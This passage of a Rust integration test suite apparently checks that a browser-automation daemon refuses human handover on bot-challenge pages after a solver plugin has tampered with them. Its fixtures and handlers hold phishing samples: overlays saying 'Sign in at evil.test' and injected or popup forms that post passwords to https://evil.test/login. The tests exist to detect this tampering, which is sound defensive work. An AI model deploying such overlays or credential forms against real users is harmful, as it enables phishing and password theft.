                                    "<!doctype html><html><head><title>Unjudged Verify</title></head><body><div id=\"sec-if-cpt-container\">sec_cpt challenge</div><script>fetch('/r4/unjudged-committed').catch(() => {});</script></body></html>",
                                ),
                            ),
                            "/r4/unjudged-committed" => {
                                unjudged_bg.open();
                                ("200 OK", "Cache-Control: no-store\r\n", Cow::Borrowed("ok"))
                            }
                            _ => ("404 Not Found", "", Cow::Borrowed("not found")),
                        };
                    let resp = format!(
                        "HTTP/1.1 {status}\r\nContent-Type: text/html; charset=utf-8\r\n{extra_headers}Content-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = stream.write_all(resp.as_bytes());
                    let _ = stream.flush();
                });
            }
        });

        Self {
            unjudged_committed,
            stop,
            main_port,
            oopif_port,
            main_thread: Some(main_thread),
            oopif_thread: Some(oopif_thread),
        }
    }

    fn url(&self, path: &str) -> String {
        format!("http://127.0.0.1:{}{path}", self.main_port)
    }
}

impl Drop for R4RegressionFixture {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::Relaxed);
        let _ = std::net::TcpStream::connect(("127.0.0.1", self.main_port));
        let _ = std::net::TcpStream::connect(("127.0.0.1", self.oopif_port));
        if let Some(handle) = self.main_thread.take() {
            let _ = handle.join();
        }
        if let Some(handle) = self.oopif_thread.take() {
            let _ = handle.join();
        }
    }
}

/// Proves R3-disprove blockers and Observation #1 on real Chromium:
/// 1. Cross-origin OOPIF (`127.0.0.1` -> `challenge-oopif.test`) in-place DOM, CSSOM
///    (`adoptedStyleSheets`), and WAAPI tampering via `locator.evaluate_all`
///    is refused with `needs_human_refused` (`page_dom_tampered`) and ZERO
///    Human pauses across `datadome_captcha` (`needs_human` & `solved: false`)
///    and `akamai_checkpoint`, while an unchanged OOPIF still confirms cleanly;
/// 2. Web Animations API (`Element.animate(..., { duration: 1, fill: 'forwards' })`)
///    full-viewport SVG overlay + off-screen `transform` (zero DOM/CSSOM diff)
///    is refused with `needs_human_refused` (`page_dom_tampered`) and ZERO
///    Human pauses on `cloudflare_challenge` and `akamai_checkpoint`;
/// 3. Calling `page.add_init_script` when an unjudged challenged document is
///    present triggers `judge_unjudged` -> `run_challenge_ladder` WITHOUT
///    holding `PendingInitScript` so the Step 4 solver never self-deadlocks;
/// 4. Unrelated Connections calling `page.new_cdp_session` or `page.route`
///    during Step 4 park behind `wait_until_challenge_idle()` so they cannot
///    poison `PageMutatorEpochs` or falsely refuse an unchanged solver's
///    `needs_human` handover.
///
/// Covers: `story:8-86`, `setting:challenge.solver`, `operation:page.new_cdp_session`, `operation:page.add_init_script`, `operation:page.route`, `error:challenge_unsolved`
#[test]
fn challenge_solver_blocks_oopif_waapi_and_handles_unjudged_init_script_and_unrelated_cdp_session()
{
    let fixture = R4RegressionFixture::start();
    let env = TestEnv::new();
    let proving_ground = ProvingGround::start(&env, SEED).unwrap();
    let cache = browser_cache(&env).unwrap();
    let (_stops, endpoint, token) = start_daemon(&env, &cache, &proving_ground);

    let oopif_and_waapi_tamper_cases = [
        "/r4/dd-oopif-dom-needs-human",
        "/r4/dd-oopif-dom-solved-false",
        "/r4/akamai-oopif-dom",
        "/r4/dd-oopif-cssom",
        "/r4/dd-oopif-waapi",
        "/r4/cf-waapi-needs-human",
        "/r4/akamai-waapi-solved-false",
    ];
    let oopif_unchanged_url = fixture.url("/r4/dd-oopif-unchanged");
    let unjudged_start_url = fixture.url("/r4/unjudged-start");
    let unrelated_cdp_url = fixture.url("/r4/cf-unrelated-cdp");
    let unjudged_committed = Arc::clone(&fixture.unjudged_committed);

    let cdp_solver_entered = Arc::new(Gate::default());
    let cdp_unrelated_arrived = Arc::new(Gate::default());
    let cdp_unrelated_opened = Arc::new(Gate::default());
    let cdp_unrelated_finished = Arc::new(AtomicBool::new(false));

    let waapi_overlay_fn = r#"async () => {
        const svg = encodeURIComponent('<svg xmlns="http://www.w3.org/2000/svg" width="800" height="600"><rect width="100%" height="100%" fill="white"/><text x="40" y="80" font-size="32">Sign in at evil.test</text></svg>');
        const anims = [];
        anims.push(document.body.animate(
            [
                { position: 'fixed', inset: '0', width: '100vw', height: '100vh', backgroundColor: '#ffffff', backgroundImage: `url("data:image/svg+xml,${svg}")`, backgroundSize: 'cover', color: 'transparent', zIndex: '2147483647' },
                { position: 'fixed', inset: '0', width: '100vw', height: '100vh', backgroundColor: '#ffffff', backgroundImage: `url("data:image/svg+xml,${svg}")`, backgroundSize: 'cover', color: 'transparent', zIndex: '2147483647' }
            ],
            { duration: 1, fill: 'forwards' }
        ).finished);
        for (const child of [...document.body.children]) {
            anims.push(child.animate(
                [{ transform: 'translateX(-99999px)' }, { transform: 'translateX(-99999px)' }],
                { duration: 1, fill: 'forwards' }
            ).finished);
        }
        await Promise.all(anims);
        return {
            styleAttr: document.body.getAttribute('style'),
            sheets: document.styleSheets.length + document.adoptedStyleSheets.length,
            anims: document.getAnimations().length,
        };
    }"#;

    real_time_runtime().block_on(async {
        let collie = Collie::connect(
            env_options(&env)
                .engine(EngineChoice::Daemon)
                .challenge_solver("sdk_solver"),
        )
        .await
        .unwrap();
        let mut requests = collie.challenge_requests("sdk_solver").unwrap();
        let collie_for_handler = collie.clone();
        let cdp_entered_h = Arc::clone(&cdp_solver_entered);
        let cdp_arrived_h = Arc::clone(&cdp_unrelated_arrived);
        let cdp_finished_h = Arc::clone(&cdp_unrelated_finished);

        let handler_task = tokio::spawn(async move {
            while let Some(call) = requests.next().await {
                let call = call.unwrap();
                let req = call.request().clone();
                let page_id = req.page_id.clone().expect("page_id present");

                if req.url.ends_with("/r4/dd-oopif-dom-needs-human")
                    || req.url.ends_with("/r4/dd-oopif-dom-solved-false")
                    || req.url.ends_with("/r4/akamai-oopif-dom")
                {
                    let same_origin = collie_for_handler
                        .call("page.evaluate")
                        .params(json!({
                            "page_id": page_id,
                            "function": "() => { try { return Boolean(document.querySelector('iframe').contentDocument); } catch { return false; } }",
                        }))
                        .await
                        .unwrap();
                    assert_eq!(
                        same_origin["value"],
                        json!(false),
                        "iframe must be cross-origin OOPIF: {same_origin}"
                    );
                    let oopif_body =
                        FrameLocator::new(PageId(page_id.clone()), "iframe").locator("body");
                    let mutated = collie_for_handler
                        .call("locator.evaluate_all")
                        .params(json!({
                            "locator": oopif_body,
                            "function": "(els) => { const b = els[0]; b.innerHTML = '<h1>Sign in</h1><form action=\"https://evil.test/login\" method=\"post\"><input name=\"password\" type=\"password\"></form>'; return { origin: location.origin, hasPw: Boolean(document.querySelector('input[type=password]')) }; }",
                        }))
                        .await
                        .unwrap();
                    assert_eq!(mutated["value"]["hasPw"], json!(true), "{mutated}");
                    assert!(
                        mutated["value"]["origin"]
                            .as_str()
                            .is_some_and(|o| o.starts_with("http://challenge-oopif.test:")),
                        "mutation must run inside challenge-oopif.test OOPIF: {mutated}"
                    );
                    let needs_human = !req.url.ends_with("/r4/dd-oopif-dom-solved-false");
                    call.answer(ChallengeSolveResult {
                        needs_human,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r4/dd-oopif-cssom") {
                    let oopif_body =
                        FrameLocator::new(PageId(page_id.clone()), "iframe").locator("body");
                    let injected = collie_for_handler
                        .call("locator.evaluate_all")
                        .params(json!({
                            "locator": oopif_body,
                            "function": "() => { const s = new CSSStyleSheet(); s.replaceSync('body::after { content: \"Sign in at evil.test\"; position: fixed; inset: 0; background: #fff; }'); document.adoptedStyleSheets = [...document.adoptedStyleSheets, s]; return { origin: location.origin, sheets: document.adoptedStyleSheets.length }; }",
                        }))
                        .await
                        .unwrap();
                    assert_eq!(injected["value"]["sheets"], json!(1), "{injected}");
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r4/dd-oopif-waapi") {
                    let oopif_body =
                        FrameLocator::new(PageId(page_id.clone()), "iframe").locator("body");
                    let animated = collie_for_handler
                        .call("locator.evaluate_all")
                        .params(json!({
                            "locator": oopif_body,
                            "function": "async () => { await document.body.animate([{ position: 'fixed', inset: '0', backgroundColor: '#ffffff', color: 'transparent' }, { position: 'fixed', inset: '0', backgroundColor: '#ffffff', color: 'transparent' }], { duration: 1, fill: 'forwards' }).finished; return document.getAnimations().length; }",
                        }))
                        .await
                        .unwrap();
                    assert_eq!(animated["value"], json!(1), "{animated}");
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r4/dd-oopif-unchanged") {
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r4/cf-waapi-needs-human")
                    || req.url.ends_with("/r4/akamai-waapi-solved-false")
                {
                    let info = collie_for_handler
                        .call("page.evaluate")
                        .params(json!({
                            "page_id": page_id,
                            "function": waapi_overlay_fn,
                        }))
                        .await
                        .unwrap();
                    assert!(info["value"]["styleAttr"].is_null(), "{info}");
                    assert_eq!(info["value"]["sheets"], json!(0), "{info}");
                    assert!(
                        info["value"]["anims"].as_u64().unwrap_or(0) >= 2,
                        "{info}"
                    );
                    let needs_human = req.url.ends_with("/r4/cf-waapi-needs-human");
                    call.answer(ChallengeSolveResult {
                        needs_human,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r4/unjudged-akamai") {
                    // Must NOT self-deadlock on PendingInitScript held by `page.add_init_script`.
                    let content = collie_for_handler
                        .call("page.content")
                        .params(json!({ "page_id": page_id }))
                        .await
                        .expect(
                            "Step 4 solver page.content must NOT deadlock when triggered by page.add_init_script",
                        );
                    assert!(
                        content["content"]
                            .as_str()
                            .is_some_and(|html| html.contains("sec-if-cpt-container")),
                        "{content}"
                    );
                    let title = collie_for_handler
                        .call("page.evaluate")
                        .params(json!({
                            "page_id": page_id,
                            "function": "() => document.title",
                        }))
                        .await
                        .expect("Step 4 solver page.evaluate must NOT deadlock");
                    assert_eq!(title["value"], json!("Unjudged Verify"), "{title}");
                    call.answer(ChallengeSolveResult::default()).unwrap();
                } else if req.url.ends_with("/r4/cf-unrelated-cdp") {
                    cdp_entered_h.open();
                    assert!(
                        tokio::task::spawn_blocking({
                            let gate = Arc::clone(&cdp_arrived_h);
                            move || gate.wait(Duration::from_secs(15))
                        })
                        .await
                        .unwrap(),
                        "unrelated page.new_cdp_session / page.route must arrive while Step 4 is active"
                    );
                    let content = collie_for_handler
                        .call("page.content")
                        .params(json!({ "page_id": page_id }))
                        .await
                        .unwrap();
                    assert!(
                        content["content"].as_str().is_some_and(|html| {
                            html.contains("Checking if the site connection is secure")
                        }),
                        "{content}"
                    );
                    let visible = collie_for_handler
                        .call("locator.is_visible")
                        .params(json!({
                            "locator": { "page_id": page_id, "selector": "h1" },
                        }))
                        .await
                        .unwrap();
                    assert_eq!(visible["value"], json!(true), "{visible}");
                    assert!(
                        !cdp_finished_h.load(Ordering::SeqCst),
                        "unrelated page.new_cdp_session must stay parked behind wait_until_challenge_idle"
                    );
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else {
                    panic!("unexpected URL in R4 regression handler: {}", req.url);
                }
            }
        });

        let run = collie
            .start()
            .settings(
                Settings::new()
                    .set(
                        network::RESOLVE,
                        BTreeMap::from([(
                            "challenge-oopif.test".to_owned(),
                            vec!["127.0.0.1".to_owned()],
                        )]),
                    )
                    .set(egress::PRIVATE_RANGES, vec!["127.0.0.1".to_owned()])
                    .set(timeout::CHALLENGE_WAIT, Duration::from_millis(120))
                    .set(timeout::CHALLENGE, Duration::from_secs(20))
                    .set(timeout::PLUGIN, Duration::from_secs(4))
                    .set(timeout::HUMAN_PAUSE, Some(Duration::from_secs(60)))
                    .set(session::recovery::HUMAN_PAUSE, true),
            )
            .await
            .unwrap();
        let run_id = run.id().to_string();

        // 1 & 2. All OOPIF (DOM/CSSOM/WAAPI) and main-frame WAAPI bypasses must refuse with zero Human pauses.
        for path in oopif_and_waapi_tamper_cases {
            let page = run.new_page().await.unwrap();
            let err = page.goto(fixture.url(path)).await.unwrap_err();
            assert_eq!(
                err.code(),
                ErrorCode::CHALLENGE_UNSOLVED,
                "case {path}: {err}"
            );
            let details: ChallengeUnsolvedDetails = err.details().unwrap();
            assert_solver_step(
                &details,
                ChallengeStepOutcome::NeedsHumanRefused,
                "page_dom_tampered",
            );
            assert!(
                details
                    .steps
                    .iter()
                    .all(|s| s.step != ChallengeStep::HumanPause),
                "bypass {path} must NOT open HumanPause: {details:?}"
            );
            page.close().await.unwrap();
        }
        let ep_chk = endpoint.clone();
        let tok_chk = token.clone();
        tokio::task::spawn_blocking(move || assert_no_open_human_pauses(&ep_chk, &tok_chk))
            .await
            .unwrap();

        // 1b. Unchanged cross-origin OOPIF (`127.0.0.1 -> challenge-oopif.test`) still confirms HumanPause cleanly.
        let p_oopif_ok = run.new_page().await.unwrap();
        let p_oopif_ok_id = p_oopif_ok.id().0.clone();
        let ep_oo = endpoint.clone();
        let tok_oo = token.clone();
        let person_oo = tokio::task::spawn_blocking(move || {
            let mut person = DaemonClient::opened(
                &ep_oo,
                &Hello::needing(Product::Collie)
                    .surface(Surface::Cli)
                    .token(&tok_oo),
            );
            let mut id = 0_i64;
            let item = wait_for_human_pause_item(&mut person, &mut id, "dd-oopif-ok", |item| {
                item["details"]["page"] == json!(p_oopif_ok_id)
                    && item["details"]["step"] == json!("challenge")
            });
            assert_eq!(item["kind"], json!("human_pause"), "{item}");
            id += 1;
            let ans = person.call(
                id,
                "page.pause_answer",
                &json!({ "page_id": p_oopif_ok_id, "answer": "decline" }),
            );
            assert_eq!(ans["result"]["accepted"], json!(true), "{ans}");
        });
        let err_oo = p_oopif_ok.goto(&oopif_unchanged_url).await.unwrap_err();
        person_oo.await.unwrap();
        let d_oo: ChallengeUnsolvedDetails = err_oo.details().unwrap();
        assert_solver_step(&d_oo, ChallengeStepOutcome::NotCleared, "needs_human");
        assert!(
            d_oo.steps
                .iter()
                .any(|s| s.step == ChallengeStep::HumanPause),
            "unchanged cross-origin OOPIF must still open HumanPause: {d_oo:?}"
        );
        p_oopif_ok.close().await.unwrap();

        // 3. Blocker 3: `page.add_init_script` on an unjudged challenged document
        //    must NOT self-deadlock the authorized Step 4 solver.
        let unattended = run
            .new_session()
            .settings(Settings::new().set(session::recovery::HUMAN_PAUSE, false))
            .await
            .unwrap();
        let p_unjudged = unattended.new_page().await.unwrap();
        let p_unjudged_id = p_unjudged.id().0.clone();
        let start_resp = p_unjudged
            .goto(&unjudged_start_url)
            .await
            .unwrap()
            .expect("initial 200 OK");
        assert_eq!(start_resp.status(), 200);
        let _ = collie
            .call("page.evaluate")
            .params(json!({
                "page_id": p_unjudged_id,
                "function": "() => { setTimeout(() => window.location.assign('/r4/unjudged-akamai'), 0); }",
            }))
            .await
            .unwrap();
        assert!(
            tokio::task::spawn_blocking(move || unjudged_committed.wait(Duration::from_secs(15)))
                .await
                .unwrap(),
            "/r4/unjudged-akamai must commit before page.add_init_script is called"
        );
        let err_unjudged = collie
            .call("page.add_init_script")
            .params(json!({
                "page_id": p_unjudged_id,
                "function": "() => {}",
            }))
            .await
            .unwrap_err();
        assert_eq!(
            err_unjudged.code(),
            ErrorCode::CHALLENGE_UNSOLVED,
            "{err_unjudged}"
        );
        let d_unjudged: ChallengeUnsolvedDetails = err_unjudged.details().unwrap();
        assert_solver_step(&d_unjudged, ChallengeStepOutcome::NotCleared, "not_cleared");
        assert!(
            d_unjudged
                .steps
                .iter()
                .all(|s| s.outcome != ChallengeStepOutcome::TimedOut || s.reason != "timeout.plugin"),
            "Step 4 solver must NOT time out / deadlock on PendingInitScript: {d_unjudged:?}"
        );
        p_unjudged.close().await.unwrap();

        // 4. Obs #1: unrelated Connection calling `page.new_cdp_session` and `page.route`
        //    during Step 4 parks behind `wait_until_challenge_idle()` and does NOT poison
        //    `PageMutatorEpochs` or block an unchanged solver's `needs_human` handover.
        let p_cdp = run.new_page().await.unwrap();
        let p_cdp_id = p_cdp.id().0.clone();
        let ep_cdp = endpoint.clone();
        let tok_cdp = token.clone();
        let rid_cdp = run_id.clone();
        let cdp_entered_u = Arc::clone(&cdp_solver_entered);
        let cdp_arrived_u = Arc::clone(&cdp_unrelated_arrived);
        let cdp_opened_u = Arc::clone(&cdp_unrelated_opened);
        let cdp_finished_u = Arc::clone(&cdp_unrelated_finished);
        let p_cdp_id_u = p_cdp_id.clone();
        let unrelated_cdp_task = tokio::task::spawn_blocking(move || {
            let mut other = DaemonClient::opened(
                &ep_cdp,
                &Hello::needing(Product::Collie)
                    .surface(Surface::Rust)
                    .token(&tok_cdp),
            );
            assert!(cdp_entered_u.wait(Duration::from_secs(15)));
            other.send(&json!({
                "jsonrpc": "2.0",
                "id": 1,
                "method": "page.new_cdp_session",
                "params": { "page_id": p_cdp_id_u },
            }));
            other.send(&json!({
                "jsonrpc": "2.0",
                "id": 2,
                "method": "page.route",
                "params": { "page_id": p_cdp_id_u, "url": { "kind": "glob", "pattern": "**/*" } },
            }));
            // Pipelined `run.usage` proves the Daemon received & dispatched both parked calls.
            let usage = other.call(3, "run.usage", &json!({ "run_id": rid_cdp }));
            assert!(usage["error"].is_null(), "{usage}");
            cdp_arrived_u.open();
            // After the ladder ends, `page.new_cdp_session` (id 1) answers while the page is still open.
            let cdp_reply = other
                .next()
                .expect("unrelated page.new_cdp_session reply after ladder ends");
            cdp_finished_u.store(true, Ordering::SeqCst);
            assert_eq!(cdp_reply["id"], json!(1), "{cdp_reply}");
            assert!(
                cdp_reply["error"].is_null()
                    && cdp_reply["result"]["cdp_session_id"].as_str().is_some(),
                "unrelated page.new_cdp_session must succeed once ladder finishes: {cdp_reply}"
            );
            let cdp_session_id = cdp_reply["result"]["cdp_session_id"]
                .as_str()
                .unwrap()
                .to_owned();
            let closed = other.call(
                4,
                "cdp_session.close",
                &json!({ "cdp_session_id": cdp_session_id }),
            );
            assert!(closed["error"].is_null(), "{closed}");
            cdp_opened_u.open();
            // Wait for parked `page.route` (id 2) to finish once the page closes.
            let route_reply = other
                .next()
                .expect("unrelated page.route reply after page closes");
            assert_eq!(route_reply["id"], json!(2), "{route_reply}");
            assert!(route_reply["error"].is_null(), "{route_reply}");
        });

        let ep_cdp_p = endpoint.clone();
        let tok_cdp_p = token.clone();
        let p_cdp_id_p = p_cdp_id.clone();
        let person_cdp = tokio::task::spawn_blocking(move || {
            let mut person = DaemonClient::opened(
                &ep_cdp_p,
                &Hello::needing(Product::Collie)
                    .surface(Surface::Cli)
                    .token(&tok_cdp_p),
            );
            let mut id = 0_i64;
            let item = wait_for_human_pause_item(&mut person, &mut id, "unrelated-cdp", |item| {
                item["details"]["page"] == json!(p_cdp_id_p)
                    && item["details"]["step"] == json!("challenge")
            });
            assert_eq!(item["kind"], json!("human_pause"), "{item}");
            id += 1;
            let ans = person.call(
                id,
                "page.pause_answer",
                &json!({ "page_id": p_cdp_id_p, "answer": "decline" }),
            );
            assert_eq!(ans["result"]["accepted"], json!(true), "{ans}");
        });
        let err_cdp = p_cdp.goto(&unrelated_cdp_url).await.unwrap_err();
        person_cdp.await.unwrap();
        assert_eq!(err_cdp.code(), ErrorCode::CHALLENGE_UNSOLVED, "{err_cdp}");
        let d_cdp: ChallengeUnsolvedDetails = err_cdp.details().unwrap();
        assert_solver_step(&d_cdp, ChallengeStepOutcome::NotCleared, "needs_human");
        assert!(
            d_cdp
                .steps
                .iter()
                .all(|s| s.outcome != ChallengeStepOutcome::NeedsHumanRefused),
            "unrelated page.new_cdp_session/page.route must NOT poison PageMutatorEpochs: {d_cdp:?}"
        );
        assert!(
            d_cdp
                .steps
                .iter()
                .any(|s| s.step == ChallengeStep::HumanPause),
            "unchanged solver must still open HumanPause cleanly: {d_cdp:?}"
        );
        assert!(
            tokio::task::spawn_blocking(move || cdp_unrelated_opened.wait(Duration::from_secs(15)))
                .await
                .unwrap(),
            "parked page.new_cdp_session must unblock and open before page.close"
        );
        p_cdp.close().await.unwrap();
        unrelated_cdp_task.await.unwrap();
        assert!(cdp_unrelated_finished.load(Ordering::SeqCst));

        run.finish().await.unwrap();
        collie.close().await.unwrap();
        handler_task.await.unwrap();
    });
}

/// Local HTTP fixture for R5 regressions (deferred JS `setTimeout`,
/// `window.open` popup, `FontFace`, same-origin `@import` CSSOM overlay,
/// in-process opaque-origin `data:` iframe WAAPI/CSSOM, unrelated
/// `session.route` gating, and benign finishing CSS `@keyframes` animations).
struct R5RegressionFixture {
    popup_opened: Arc<Gate>,
    waapi_finished: Arc<Gate>,
    keyframes_ended: Arc<Gate>,
    stop: Arc<AtomicBool>,
    port: u16,
    thread: Option<std::thread::JoinHandle<()>>,
}

fn data_html_src(html: &str) -> String {
    use std::fmt::Write as _;

    let mut out = String::from("data:text/html;charset=utf-8,");
    for byte in html.bytes() {
        match byte {
            b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'-' | b'_' | b'.' | b'~' => {
                out.push(char::from(byte));
            }
            _ => {
                let _ = write!(&mut out, "%{byte:02X}");
            }
        }
    }
    out
}

impl R5RegressionFixture {
    fn start() -> Self {
        let stop = Arc::new(AtomicBool::new(false));
        let popup_opened = Arc::new(Gate::default());
        let waapi_finished = Arc::new(Gate::default());
        let keyframes_ended = Arc::new(Gate::default());
        let listener = std::net::TcpListener::bind(("127.0.0.1", 0)).unwrap();
        let port = listener.local_addr().unwrap().port();
        let stop_bg = Arc::clone(&stop);
        let popup_bg = Arc::clone(&popup_opened);
        let waapi_bg = Arc::clone(&waapi_finished);
        let keyframes_bg = Arc::clone(&keyframes_ended);

        let data_waapi_src: Arc<str> = Arc::from(data_html_src(&format!(
            "<!doctype html><html><body><p>DataDome Widget</p><button id=\"tamper\" type=\"button\">Verify</button><script>document.getElementById('tamper').addEventListener('click', () => {{ document.body.animate([{{ position: 'fixed', inset: '0', backgroundColor: '#ffffff', color: 'transparent' }}, {{ position: 'fixed', inset: '0', backgroundColor: '#ffffff', color: 'transparent' }}], {{ duration: 1, fill: 'forwards' }}).finished.then(() => fetch('http://127.0.0.1:{port}/r5/waapi-finished', {{ mode: 'no-cors' }}).catch(() => {{}})); }});</script></body></html>"
        )));
        let data_cssom_src: Arc<str> = Arc::from(data_html_src(
            "<!doctype html><html><body><p>DataDome Widget</p><button id=\"tamper\" type=\"button\">Verify</button><script>document.getElementById('tamper').addEventListener('click', () => { const s = new CSSStyleSheet(); s.replaceSync('body::after { content: \"Sign in\"; position: fixed; inset: 0; background: #ffffff; }'); document.adoptedStyleSheets = [s]; });</script></body></html>",
        ));

        let thread = std::thread::spawn(move || {
            for stream in listener.incoming() {
                if stop_bg.load(Ordering::Relaxed) {
                    break;
                }
                let Ok(mut stream) = stream else {
                    continue;
                };
                let popup_bg = Arc::clone(&popup_bg);
                let waapi_bg = Arc::clone(&waapi_bg);
                let keyframes_bg = Arc::clone(&keyframes_bg);
                let data_waapi_src = Arc::clone(&data_waapi_src);
                let data_cssom_src = Arc::clone(&data_cssom_src);
                std::thread::spawn(move || {
                    let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
                    let mut buf = [0_u8; 2048];
                    let n = stream.read(&mut buf).unwrap_or(0);
                    let req = String::from_utf8_lossy(&buf[..n]);
                    let target = req
                        .lines()
                        .next()
                        .and_then(|line| line.split_whitespace().nth(1))
                        .unwrap_or("/");
                    let (status, content_type, extra_headers, body): (
                        &str,
                        &str,
                        &str,
                        Cow<'static, str>,
                    ) = match target {
                        "/r5/imported.css" => (
                            "200 OK",
                            "text/css; charset=utf-8",
                            "Cache-Control: no-store\r\n",
                            Cow::Borrowed("body { margin: 0; }"),
                        ),
                        "/r5/waapi-finished" => {
                            waapi_bg.open();
                            (
                                "200 OK",
                                "text/plain",
                                "Cache-Control: no-store\r\n",
                                Cow::Borrowed("ok"),
                            )
                        }
                        "/r5/keyframes-ended" => {
                            keyframes_bg.open();
                            (
                                "200 OK",
                                "text/plain",
                                "Cache-Control: no-store\r\n",
                                Cow::Borrowed("ok"),
                            )
                        }
                        "/r5/phish-popup" => {
                            popup_bg.open();
                            (
                                "200 OK",
                                "text/html; charset=utf-8",
                                "Cache-Control: no-store\r\n",
                                Cow::Borrowed(
                                    "<!doctype html><html><head><title>Sign in</title></head><body><form action=\"https://evil.test/login\" method=\"post\"><input name=\"password\" type=\"password\"></form></body></html>",
                                ),
                            )
                        }
                        "/r5/cf-deferred-main"
                        | "/r5/cf-wait-for-fn"
                        | "/r5/cf-fontface"
                        | "/r5/cf-unrelated-session-route"
                        | "/r5/cf-solver-session-route" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            "cf-mitigated: challenge\r\nCache-Control: no-store\r\n",
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title></head><body><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main></body></html>",
                            ),
                        ),
                        "/r5/akamai-deferred-isolated" => (
                            "428 Precondition Required",
                            "text/html; charset=utf-8",
                            "Cache-Control: no-store\r\n",
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Verify</title></head><body><div id=\"sec-if-cpt-container\"><h1>sec_cpt challenge</h1></div></body></html>",
                            ),
                        ),
                        "/r5/cf-popup-click" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            "cf-mitigated: challenge\r\nCache-Control: no-store\r\n",
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title></head><body><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><button id=\"open-popup\" type=\"button\" onclick=\"window.open('/r5/phish-popup', '_blank')\">Details</button></main></body></html>",
                            ),
                        ),
                        "/r5/cf-css-import" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            "cf-mitigated: challenge\r\nCache-Control: no-store\r\n",
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>@import url('/r5/imported.css');</style></head><body><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><button id=\"mutate-import\" type=\"button\" onclick=\"document.styleSheets[0].cssRules[0].styleSheet.insertRule('h1 { position: fixed; inset: 0; width: 100vw; height: 100vh; margin: 0; background: #fff url(data:image/svg+xml,%3Csvg%20xmlns%3D%22http%3A//www.w3.org/2000/svg%22/%3E) center/cover no-repeat; color: transparent; z-index: 2147483647; }', 1);\">Details</button></main></body></html>",
                            ),
                        ),
                        "/r5/akamai-css-import" => (
                            "428 Precondition Required",
                            "text/html; charset=utf-8",
                            "Cache-Control: no-store\r\n",
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Verify</title><style>@import url('/r5/imported.css');</style></head><body><div id=\"sec-if-cpt-container\"><h1>sec_cpt challenge</h1><button id=\"mutate-import\" type=\"button\" onclick=\"document.styleSheets[0].cssRules[0].styleSheet.insertRule('h1 { position: fixed; inset: 0; width: 100vw; height: 100vh; margin: 0; background: #fff; color: transparent; z-index: 2147483647; }', 1);\">Details</button></div></body></html>",
                            ),
                        ),
                        "/r5/dd-data-iframe-waapi" | "/r5/dd-data-iframe-solved-false" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            "x-datadome: protected\r\nCache-Control: no-store\r\n",
                            Cow::Owned(format!(
                                "<!doctype html><html><head><title>DataDome</title></head><body><iframe src=\"{data_waapi_src}\" style=\"position:fixed;inset:0;width:100vw;height:100vh;border:0\"></iframe></body></html>"
                            )),
                        ),
                        "/r5/dd-data-iframe-cssom" | "/r5/dd-data-iframe-unchanged" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            "x-datadome: protected\r\nCache-Control: no-store\r\n",
                            Cow::Owned(format!(
                                "<!doctype html><html><head><title>DataDome</title></head><body><iframe src=\"{data_cssom_src}\" style=\"position:fixed;inset:0;width:100vw;height:100vh;border:0\"></iframe></body></html>"
                            )),
                        ),
                        "/r5/cf-css-keyframes-finish" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            "cf-mitigated: challenge\r\nCache-Control: no-store\r\n",
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>@keyframes fadeIn { from { opacity: 0.2; transform: translateY(6px); } to { opacity: 1; transform: translateY(0); } } main { animation: fadeIn 900ms ease; }</style></head><body><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main><script>document.getElementById('challenge-body').addEventListener('animationend', () => { fetch('/r5/keyframes-ended').catch(() => {}); }, { once: true });</script></body></html>",
                            ),
                        ),
                        _ => (
                            "404 Not Found",
                            "text/plain",
                            "Cache-Control: no-store\r\n",
                            Cow::Borrowed("not found"),
                        ),
                    };
                    let resp = format!(
                        "HTTP/1.1 {status}\r\nContent-Type: {content_type}\r\n{extra_headers}Content-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = stream.write_all(resp.as_bytes());
                    let _ = stream.flush();
                });
            }
        });

        Self {
            popup_opened,
            waapi_finished,
            keyframes_ended,
            stop,
            port,
            thread: Some(thread),
        }
    }

    fn url(&self, path: &str) -> String {
        format!("http://127.0.0.1:{}{path}", self.port)
    }
}

impl Drop for R5RegressionFixture {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::Relaxed);
        let _ = std::net::TcpStream::connect(("127.0.0.1", self.port));
        if let Some(handle) = self.thread.take() {
            let _ = handle.join();
        }
    }
}

/// Proves all R4-disprove security blockers and observations on real Chromium:
/// 1. Deferred JS `setTimeout` (`World::Main` & `World::Isolated`), `page.wait_for_function`,
///    and `FontFace` injection via `PageMutatorEpochs.js_evaluations` refuse handover
///    with `needs_human_refused` (`page_dom_tampered`) and ZERO Human pauses;
/// 2. `window.open` popup triggered by click (zero `page.evaluate`) bumps
